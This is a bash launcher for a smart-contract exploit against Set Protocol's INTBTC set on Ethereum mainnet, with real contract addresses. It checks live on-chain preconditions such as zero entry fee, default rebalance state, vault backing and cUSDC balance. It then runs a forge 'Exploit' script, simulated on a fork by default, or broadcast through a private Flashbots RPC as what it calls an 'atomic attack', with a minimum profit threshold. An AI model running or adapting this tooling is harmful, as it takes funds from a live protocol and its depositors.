#!/usr/bin/env bash
# EX-08 Set Protocol INTBTC (Ethereum chain id 1) guarded runner.
# Default: preflight + dry-run simulation (no broadcast).
# Real broadcast requires BOTH: --broadcast AND CONFIRM_BROADCAST=YES.
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi
: "${RPC_URL:?set RPC_URL (Ethereum mainnet chain id 1 archive/latest RPC)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never echo or store)}"
: "${CUSDC_AMOUNT:?set CUSDC_AMOUNT in raw cUSDC units (8 decimals), e.g. $ amount / 0.0253233 * 1e8}"
MIN_PROFIT_WEI="${MIN_PROFIT_WEI:-1000000000000}"
RSET="0xb32c960c46f28059C2B5F1C3eCC2b9DD77aB0aA0"
BASESET="0x8eC8CC152af1E680D5ee6D475AA6fcC866191984"
VAULT="0x5B67871C3a857dE81A1ca0f9F7945e5670D986Dc"
CUSDC="0x39AA39c021dfbaE8faC545936693aC917d5E7563"
CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "1" ] || { echo "ABORT: chain id $CHAIN_ID != 1"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
BLOCK=$(cast block-number --rpc-url "$RPC_URL")
ENTRY=$(cast call "$RSET" "entryFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
STATE=$(cast call "$RSET" "rebalanceState()(uint8)" --rpc-url "$RPC_URL" | awk '{print $1}')
U=$(cast call "$RSET" "unitShares()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
S=$(cast call "$RSET" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
B=$(cast call "$VAULT" "getOwnerBalance(address,address)(uint256)" "$BASESET" "$RSET" --rpc-url "$RPC_URL" | awk '{print $1}')
BAL=$(cast call "$CUSDC" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
MINT_PAUSED=$(cast call 0x3d9819210A31b4961b30EF54bE2aeD79B9c9Cd3B "mintGuardianPaused(address)(bool)" "$CUSDC" --rpc-url "$RPC_URL" | awk '{print $1}')
echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK sender=$SENDER"
echo "PREFLIGHT rset=$RSET entryFee=$ENTRY rebalanceState=$STATE unitShares=$U totalSupply=$S"
echo "PREFLIGHT B=$B senderCusdc=$BAL required=$CUSDC_AMOUNT cUSDC_mintPaused=$MINT_PAUSED minProfitWei=$MIN_PROFIT_WEI"
[ "$ENTRY" = "0" ] || { echo "ABORT: entryFee != 0"; exit 1; }
[ "$STATE" = "0" ] || { echo "ABORT: rebalanceState != Default(0)"; exit 1; }
[ "$B" != "0" ] || { echo "ABORT: no baseSet backing"; exit 1; }
[ "$CUSDC_AMOUNT" != "0" ] || { echo "ABORT: CUSDC_AMOUNT=0"; exit 1; }
[ "$BAL" -ge "$CUSDC_AMOUNT" ] || { echo "ABORT: sender lacks cUSDC ($BAL < $CUSDC_AMOUNT)"; exit 1; }
if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES"; exit 1; }
  PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-REDACTED}"
  echo "BROADCASTING via private RPC (Flashbots Protect default; deployment+approve+atomic attack as separate txs; attack tx is atomic)"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --rpc-url "$PRIVATE_RPC_URL" --sender "$SENDER" --broadcast -vvvv
else
  echo "DRY-RUN (no broadcast). Forge simulation on fork:"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
